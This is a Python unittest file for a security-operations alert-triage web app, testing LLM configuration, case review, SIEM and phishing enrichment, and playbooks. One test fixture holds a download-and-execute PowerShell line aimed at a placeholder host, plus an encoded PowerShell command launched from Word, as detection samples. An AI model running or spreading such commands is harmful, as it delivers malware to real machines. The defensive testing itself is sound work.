import json
import stat
import unittest
from datetime import datetime, timezone
from pathlib import Path
from tempfile import TemporaryDirectory
from unittest.mock import AsyncMock, patch

from fastapi.testclient import TestClient

import app as triage_app
from app import AlertPayload, CASES_DB, _phishtool_payload, app


class HumanReviewTests(unittest.TestCase):
    def setUp(self):
        self.client = TestClient(app)
        self.case_id = "CASE-TEST-REVIEW"
        CASES_DB[self.case_id] = {
            "case_id": self.case_id,
            "created_at": datetime.now(timezone.utc).isoformat(),
            "hitl_status": "PENDING_HUMAN_REVIEW",
            "structured_result": {"rule_tuning": {"proposed_condition": "initial"}},
            "trace": [],
        }

    def tearDown(self):
        CASES_DB.pop(self.case_id, None)

    def test_analyst_console_serves_case_queue(self):
        response = self.client.get("/")

        self.assertEqual(response.status_code, 200)
        self.assertIn("SOC Alert Triage", response.text)
        self.assertIn('id="caseSearch"', response.text)
        self.assertIn('id="queuedCases"', response.text)
        self.assertIn('id="processingCases"', response.text)
        self.assertIn('id="pendingCases"', response.text)
        self.assertIn('id="configurationView"', response.text)
        self.assertIn("SIEM write-back:", response.text)
        self.assertIn('id="healthStatus"', response.text)
        self.assertIn('SIEM ${siemStatus.replaceAll', response.text)
        self.assertIn('id="openRouterApiKeyInput"', response.text)
        self.assertIn('id="llmModelsInput"', response.text)
        self.assertIn('id="saveLlmConfigButton"', response.text)
        self.assertIn('fetch("/api/config/llm"', response.text)
        self.assertNotIn('id="alertInput"', response.text)
        self.assertNotIn('submitAlert()', response.text)

    def test_openrouter_config_requires_token_and_persists_free_model_pool(self):
        names = (
            "OPENROUTER_API_KEY",
            "OPENROUTER_BASE_URL",
            "EXPLICIT_LLM_BASE_URL",
            "LLM_CONFIGURED",
            "ENDPOINT_HOST",
            "CUSTOM_LLM_ENDPOINT",
            "ENV_MODELS",
            "SELECTED_LLM_MODEL",
            "CANDIDATE_MODELS",
            "FREE_MODELS_ONLY",
            "AUTO_FALLBACK_FREE",
            "SKIPPED_CONFIG_MODELS",
        )
        previous = {name: getattr(triage_app, name) for name in names}

        def restore_settings():
            for name, value in previous.items():
                setattr(triage_app, name, value)

        self.addCleanup(restore_settings)
        with TemporaryDirectory() as directory:
            config_path = Path(directory) / "openrouter.json"
            verify_result = {
                "available_models": ["langchain/raven-1:free", "google/gemma-4-31b-it:free"],
                "unavailable_models": ["nvidia/nemotron-3.5-decision-8b:free"],
                "live_catalog_count": 300,
                "live_free_count": 25,
            }
            with patch("app.OPENROUTER_CONFIG_PATH", str(config_path)), patch(
                "app.TRIAGE_CONFIG_TOKEN", "config-secret"
            ), patch(
                "app.verify_openrouter_settings", new_callable=AsyncMock, return_value=verify_result
            ) as verify:
                payload = {
                    "api_key": "test-openrouter-key",
                    "models_text": (
                        "langchain/raven-1:free nvidia/nemotron-3.5-decision-8b:free "
                        "nvidia/nemotron-3.5-embed-1b:free openai/gpt-4o-mini "
                        "google/gemma-4-31b-it:free"
                    ),
                    "free_only": True,
                    "auto_fallback_free": True,
                }
                unauthorized = self.client.post("/api/config/llm", json=payload)
                saved = self.client.post(
                    "/api/config/llm",
                    json=payload,
                    headers={"Authorization": "Bearer config-secret"},
                )
                status = self.client.get("/api/config/llm").json()

                expected_chat = [
                    "langchain/raven-1:free",
                    "nvidia/nemotron-3.5-decision-8b:free",
                    "google/gemma-4-31b-it:free",
                ]
                self.assertEqual(unauthorized.status_code, 401)
                self.assertEqual(saved.status_code, 200)
                body = saved.json()
                self.assertEqual(body["models"], expected_chat)
                self.assertEqual(body["skipped_embed_models"], ["nvidia/nemotron-3.5-embed-1b:free"])
                self.assertEqual(body["skipped_non_free_models"], ["openai/gpt-4o-mini"])
                self.assertEqual(triage_app.OPENROUTER_API_KEY, "test-openrouter-key")
                self.assertEqual(triage_app.CANDIDATE_MODELS, expected_chat)
                self.assertTrue(status["api_key_configured"])
                self.assertNotIn("api_key", status)
                verify.assert_awaited_once_with("test-openrouter-key", expected_chat)
                persisted = json.loads(config_path.read_text())
                self.assertEqual(persisted["api_key"], "test-openrouter-key")
                self.assertEqual(persisted["models"], expected_chat)
                self.assertEqual(stat.S_IMODE(config_path.stat().st_mode), 0o600)

                # Updating model list without re-entering API key reuses saved key
                updated = self.client.post(
                    "/api/config/llm",
                    json={"models_text": "google/gemma-4-31b-it:free", "free_only": True},
                    headers={"Authorization": "Bearer config-secret"},
                )
                self.assertEqual(updated.status_code, 200)
                self.assertEqual(triage_app.CANDIDATE_MODELS, ["google/gemma-4-31b-it:free"])

    def test_openrouter_config_does_not_save_unverified_credentials(self):
        with patch("app.TRIAGE_CONFIG_TOKEN", ""), patch(
            "app.verify_openrouter_settings",
            new_callable=AsyncMock,
            side_effect=triage_app.HTTPException(status_code=422, detail="Invalid OpenRouter key"),
        ), patch("app._persist_openrouter_settings") as persist:
            response = self.client.post(
                "/api/config/llm",
                json={"api_key": "invalid-key", "model": "google/gemma-4-31b-it:free"},
            )

        self.assertEqual(response.status_code, 422)
        persist.assert_not_called()

    def test_openrouter_config_rejects_only_embedding_models(self):
        with patch("app.TRIAGE_CONFIG_TOKEN", ""):
            response = self.client.post(
                "/api/config/llm",
                json={
                    "api_key": "test-key",
                    "models_text": "nvidia/nemotron-3.5-embed-1b:free nvidia/nemotron-3.5-embed-8b:free",
                    "free_only": True,
                },
            )
        self.assertEqual(response.status_code, 422)
        self.assertIn("embedding", response.json()["detail"].lower())

    def test_enqueue_deduplicates_by_alert_id_and_processes_async(self):
        alert_id = "alert-async-dedup-1"
        triage_app.ALERT_INDEX.pop(alert_id, None)
        with patch("app.query_splunk_context", new_callable=AsyncMock, return_value={
            "status": "ok", "query": {}, "events": [], "active_rules": [],
        }), patch("app.query_phishtool", new_callable=AsyncMock, return_value={
            "status": "skipped_no_indicators", "job_id": None, "report": None,
        }), patch("app.LLM_CONFIGURED", False):
            with TestClient(app) as client:
                first = client.post(
                    "/triage/enqueue",
                    json={
                        "datasource": "sysmon",
                        "rule_name": "Test Rule",
                        "details": {"alert_id": alert_id, "host.name": "win-1"},
                    },
                )
                second = client.post(
                    "/triage/enqueue",
                    json={
                        "datasource": "sysmon",
                        "rule_name": "Test Rule",
                        "details": {"alert_id": alert_id, "host.name": "win-1"},
                    },
                )
                self.assertEqual(first.status_code, 202)
                self.assertEqual(second.status_code, 202)
                case_id = first.json()["case_id"]
                self.assertEqual(second.json()["case_id"], case_id)

                # Wait briefly for worker to finish
                import time
                deadline = time.monotonic() + 5.0
                while time.monotonic() < deadline:
                    detail = client.get(f"/cases/{case_id}").json()
                    if detail["pipeline_status"] == "READY_FOR_REVIEW":
                        break
                    time.sleep(0.05)
                self.assertEqual(detail["pipeline_status"], "READY_FOR_REVIEW")
                self.assertEqual(detail["hitl_status"], "PENDING_HUMAN_REVIEW")
        CASES_DB.pop(case_id, None)
        triage_app.ALERT_INDEX.pop(alert_id, None)

    def test_llm_cooldown_switches_on_429_queue_error(self):
        triage_app.MODEL_HEALTH.clear()
        self.addCleanup(triage_app.MODEL_HEALTH.clear)

        class FakeResponse:
            def __init__(self, status_code, body, headers=None):
                self.status_code = status_code
                self._body = body
                self.text = json.dumps(body) if isinstance(body, dict) else str(body)
                self.headers = headers or {}

            def json(self):
                return self._body

        calls = []

        async def fake_post(url, headers=None, json=None):
            model = json["model"]
            calls.append(model)
            if model == "model/a:free":
                return FakeResponse(429, {"error": {"message": "Rate limit / wait queue"}}, {"retry-after": "120"})
            return FakeResponse(
                200,
                {
                    "choices": [{
                        "message": {
                            "content": '{"verdict":"Suspicious","confidence":77,"key_evidence":["e1"],"recommended_action":"check","rule_tuning":{"target_rule":"R","tuning_needed":false,"problem":"","proposed_condition":"","example_query":""}}'
                        }
                    }]
                },
            )

        with patch.object(triage_app, "LLM_CONFIGURED", True), \
             patch.object(triage_app, "OPENROUTER_API_KEY", "sk-test"), \
             patch.object(triage_app, "CANDIDATE_MODELS", ["model/a:free", "model/b:free"]), \
             patch.object(triage_app, "AUTO_FALLBACK_FREE", False), \
             patch.dict(triage_app.CATALOG_CACHE, {"status": "ok_live_catalog", "base_url": triage_app.OPENROUTER_BASE_URL, "live_ids": ["model/a:free", "model/b:free"], "fetched_at": 1e18}), \
             patch("app.query_splunk_context", new_callable=AsyncMock, return_value={"status": "ok", "query": {}, "events": [], "active_rules": []}), \
             patch("app.query_phishtool", new_callable=AsyncMock, return_value={"status": "skipped_no_indicators", "job_id": None, "report": None}), \
             patch("httpx.AsyncClient.post", side_effect=fake_post):
            res1 = self.client.post("/triage", json={"datasource": "sysmon", "rule_name": "R", "details": {"host.name": "h1"}})
            self.assertEqual(res1.status_code, 200)
            self.assertEqual(res1.json()["model_used"], "model/b:free")
            self.assertEqual(calls, ["model/a:free", "model/b:free"])

            # Next alert should skip model/a:free because it's on cooldown
            res2 = self.client.post("/triage", json={"datasource": "sysmon", "rule_name": "R", "details": {"host.name": "h2"}})
            self.assertEqual(res2.status_code, 200)
            self.assertEqual(res2.json()["model_used"], "model/b:free")
            self.assertEqual(calls, ["model/a:free", "model/b:free", "model/b:free"])
            CASES_DB.pop(res1.json()["case_id"], None)
            CASES_DB.pop(res2.json()["case_id"], None)

    def test_health_reports_unconfigured_connectors(self):
        with patch("app.LLM_CONFIGURED", False):
            response = self.client.get("/health")

        self.assertEqual(response.status_code, 200)
        connector_status = {item["id"]: item["status"] for item in response.json()["connectors"]}
        self.assertEqual(connector_status["siem_search"], "NOT_CONFIGURED")
        self.assertEqual(connector_status["siem_writeback"], "NOT_CONFIGURED")
        self.assertEqual(connector_status["phishtool_enrichment"], "NOT_CONFIGURED")
        self.assertEqual(connector_status["siem_ingestion"], "AVAILABLE")

    def test_health_reports_live_connector_probe_results(self):
        probes = [
            {"status": "CONNECTED", "details": "Health endpoint responded successfully."},
            {"status": "DISCONNECTED", "details": "Health probe failed (ConnectError)."},
        ]
        with patch("app.SPLUNK_BASE_URL", "http://splunk-light:8089"), patch(
            "app.PHISHTOOL_URL", "http://phishtool:8010"
        ), patch("app._probe_connector", new_callable=AsyncMock, side_effect=probes) as probe, patch(
            "app.LLM_CONFIGURED", False
        ):
            response = self.client.get("/health")

        self.assertEqual(response.status_code, 200)
        connector_status = {item["id"]: item for item in response.json()["connectors"]}
        self.assertEqual(connector_status["siem_search"]["status"], "CONNECTED")
        self.assertEqual(connector_status["siem_writeback"]["status"], "CONNECTED")
        self.assertEqual(connector_status["phishtool_enrichment"]["status"], "DISCONNECTED")
        self.assertIn("ConnectError", connector_status["phishtool_enrichment"]["details"])
        self.assertEqual(probe.await_count, 2)

    def test_rejects_unknown_decision(self):
        response = self.client.post(
            f"/cases/{self.case_id}/review",
            json={"decision": "approve_everything"},
        )

        self.assertEqual(response.status_code, 422)
        self.assertEqual(CASES_DB[self.case_id]["hitl_status"], "PENDING_HUMAN_REVIEW")

    def test_review_is_recorded_once(self):
        response = self.client.post(
            f"/cases/{self.case_id}/review",
            json={"decision": "approved_verdict_only", "analyst_notes": "Verified"},
        )

        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()["hitl_status"], "APPROVED_VERDICT_REJECTED_TUNING")
        self.assertEqual(response.json()["writeback"]["status"], "NOT_CONFIGURED")
        self.assertEqual(len(CASES_DB[self.case_id]["trace"]), 2)
        self.assertEqual(CASES_DB[self.case_id]["trace"][-1]["status"], "not_configured")

        duplicate = self.client.post(
            f"/cases/{self.case_id}/review",
            json={"decision": "escalated_override"},
        )
        self.assertEqual(duplicate.status_code, 409)
        self.assertEqual(len(CASES_DB[self.case_id]["trace"]), 2)

    def test_siem_context_is_traced_before_llm_and_included_in_case(self):
        context = {
            "status": "ok",
            "query": {"host": "win-3459", "process_name": "svchost.exe"},
            "events": [{"host": "win-3459", "process_name": "svchost.exe"}],
            "active_rules": [{"name": "Uncommon Parent-Child Process Relationship"}],
        }
        with patch("app.query_splunk_context", new_callable=AsyncMock, return_value=context), patch(
            "app.LLM_CONFIGURED", False
        ):
            response = self.client.post(
                "/triage",
                json={
                    "datasource": "sysmon",
                    "rule_name": "Uncommon Parent-Child Process Relationship",
                    "details": {
                        "host.name": "win-3459",
                        "process.name": "svchost.exe",
                        "process.parent.name": "services.exe",
                        "process.command_line": "svchost.exe -k wsappx -p",
                    },
                },
            )
        self.assertEqual(response.status_code, 200)
        case = response.json()
        names = [item["agent"] for item in case["trace"]]
        self.assertLess(names.index("2.1 Host & Process SIEM Investigation"), names.index("4. OpenAI-compatible LLM Agent"))
        self.assertEqual(case["siem_context"]["events"][0]["host"], "win-3459")
        self.assertEqual(case["trace"][1]["output"]["siem_context"]["status"], "ok")

    def test_phishtool_queue_result_is_included_before_llm(self):
        report = {
            "analysis": {"status": "completed"},
            "risk": {"score": 55, "severity": "SUSPICIOUS", "triggered_rules": []},
        }
        with patch("app.query_splunk_context", new_callable=AsyncMock, return_value={
            "status": "ok", "query": {"sender": "invoice@sender.invalid"},
            "events": [], "active_rules": [],
        }), patch("app.query_phishtool", new_callable=AsyncMock, return_value={
            "status": "ok", "job_id": "job-123", "report": report,
        }) as phishtool, patch("app.LLM_CONFIGURED", False):
            response = self.client.post(
                "/triage",
                json={
                    "datasource": "email",
                    "rule_name": "External Sender + Unusual TLD",
                    "details": {
                        "sender": "invoice@sender.invalid",
                        "subject": "Invoice",
                        "content": "Please review",
                        "has_link": True,
                    },
                },
            )
        self.assertEqual(response.status_code, 200)
        case = response.json()
        names = [item["agent"] for item in case["trace"]]
        self.assertLess(names.index("3. PhishTool Queue Sub-Agent"), names.index("4. OpenAI-compatible LLM Agent"))
        self.assertEqual(case["phishtool_context"]["report"], report)
        self.assertIn("Suspicious", case["structured_result"]["verdict"])
        phish_step = next(item for item in case["trace"] if item["agent"] == "3. PhishTool Queue Sub-Agent")
        self.assertEqual(phish_step["output"]["job_id"], "job-123")
        phishtool.assert_awaited_once()
        CASES_DB.pop(case["case_id"], None)

    def test_phishtool_queue_payload_uses_eml_base64_contract(self):
        payload = _phishtool_payload(AlertPayload(
            datasource="email",
            details={
                "raw_eml_base64": "RnJvbTogdGVzdEBleGFtcGxlLmludmFsaWQK",
                "email": {"sender": "test@example.invalid"},
            },
        ))
        self.assertEqual(payload, {"eml_base64": "RnJvbTogdGVzdEBleGFtcGxlLmludmFsaWQK"})

    def test_case_review_requires_configured_bearer_token(self):
        with patch("app.TRIAGE_REVIEW_TOKEN", "review-secret"):
            missing = self.client.get("/cases")
            accepted = self.client.get("/cases", headers={"Authorization": "Bearer review-secret"})
        self.assertEqual(missing.status_code, 401)
        self.assertEqual(accepted.status_code, 200)

    def test_approved_all_posts_rule_tuning_and_audits_response(self):
        case = CASES_DB[self.case_id]
        case["rule_name"] = "Uncommon Parent-Child Process Relationship"
        case["structured_result"]["rule_tuning"] = {
            "target_rule": "Uncommon Parent-Child Process Relationship",
            "tuning_needed": True,
            "proposed_condition": 'NOT (process.name="svchost.exe" AND process.command_line="*-k wsappx*")',
        }
        case["alert"] = {"details": {"alert_id": "alert-123"}}
        with patch("app.SPLUNK_BASE_URL", "http://splunk-light:8089"), patch(
            "app.splunk_post", return_value={"status": "UPDATED"}
        ) as splunk_post:
            response = self.client.post(
                f"/cases/{self.case_id}/review",
                json={"decision": "approved_all", "reviewer": "Tier 2"},
            )
        self.assertEqual(response.status_code, 200)
        self.assertEqual(splunk_post.call_count, 2)
        self.assertIn("/api/rules/Uncommon%20Parent-Child%20Process%20Relationship/tune", splunk_post.call_args_list[0].args[0])
        self.assertEqual(response.json()["writeback"]["status"], "COMPLETED")
        self.assertEqual(CASES_DB[self.case_id]["audit_log"][0]["writeback"]["status"], "COMPLETED")

    def test_process_playbook_elevates_verdict_and_hands_iocs_to_phishtool(self):
        playbook = {
            "status": "ok",
            "command_analysis": {
                "risk_score": 85,
                "severity": "HIGH",
                "lolbins": ["powershell.exe"],
                "decoded_strings": [{"decoded": "IEX (DownloadString('https://drop.invalid/x.ps1'))"}],
            },
            "prevalence": {"rarity": "RARE_FIRST_SEEN", "total_matches": 1, "distinct_hosts": 1},
            "correlated_emails": {"match_count": 1, "matches": [{"sender": "bad@phish.invalid"}]},
            "extracted_network_iocs": {"urls": ["https://drop.invalid/x.ps1"], "domains": ["drop.invalid"], "ips": []},
        }
        with patch.object(triage_app, "TOOL_GATEWAY_URL", "http://tool-gateway:8020"), \
             patch.object(triage_app, "LLM_CONFIGURED", False), \
             patch("app.query_splunk_context", new_callable=AsyncMock, return_value={"status": "ok", "events": [], "active_rules": []}), \
             patch("app.run_process_playbook", new_callable=AsyncMock, return_value=playbook), \
             patch("app.query_phishtool", new_callable=AsyncMock, return_value={"status": "ok", "job_id": "j-ioc", "report": {"risk": {"score": 40, "severity": "SUSPICIOUS"}}}) as phish_mock:
            res = self.client.post(
                "/triage",
                json={
                    "datasource": "sysmon",
                    "rule_name": "Uncommon Parent-Child Process Relationship",
                    "details": {
                        "host.name": "win-wkst-14",
                        "process.parent.name": "winword.exe",
                        "process.name": "powershell.exe",
                        "process.command_line": "powershell.exe -enc SQBFAFgA",
                    },
                },
            )
        self.assertEqual(res.status_code, 200)
        case = res.json()
        self.assertIn("True Positive", case["structured_result"]["verdict"])
        self.assertEqual(case["playbook_context"]["command_analysis"]["risk_score"], 85)
        self.assertIn("https://drop.invalid/x.ps1", phish_mock.call_args.kwargs["extra_iocs"]["urls"])
        CASES_DB.pop(case["case_id"], None)

    def test_playbooks_catalog_and_matching(self):
        html = self.client.get("/").text
        self.assertIn('id="playbooksView"', html)
        self.assertIn('data-view="playbooks"', html)

        res = self.client.get("/api/playbooks")
        self.assertEqual(res.status_code, 200)
        ids = [p["id"] for p in res.json()["playbooks"]]
        self.assertEqual(ids, ["PB-001", "PB-002", "PB-003"])

        with patch.object(triage_app, "LLM_CONFIGURED", False), \
             patch("app.query_splunk_context", new_callable=AsyncMock, return_value={"status": "ok", "events": [], "active_rules": []}), \
             patch("app.query_phishtool", new_callable=AsyncMock, return_value={"status": "skipped_no_indicators", "job_id": None, "report": None}):
            c_email = self.client.post("/triage", json={"datasource": "email", "details": {"sender": "a@b.invalid"}}).json()
            c_sysmon = self.client.post("/triage", json={"datasource": "sysmon", "details": {"host.name": "h1"}}).json()
            c_other = self.client.post("/triage", json={"datasource": "firewall", "details": {"ip": "1.2.3.4"}}).json()

        self.assertEqual(c_email["playbook_id"], "PB-001")
        self.assertEqual(c_sysmon["playbook_id"], "PB-002")
        self.assertEqual(c_other["playbook_id"], "PB-003")
        # PB-002 sysmon alert with no URLs must NOT run/trace PhishTool
        self.assertEqual(c_sysmon["phishtool_context"]["status"], "not_in_playbook")
        self.assertFalse(any("PhishTool" in s["agent"] for s in c_sysmon["trace"]))
        for c in (c_email, c_sysmon, c_other):
            CASES_DB.pop(c["case_id"], None)


if __name__ == "__main__":
    unittest.main()
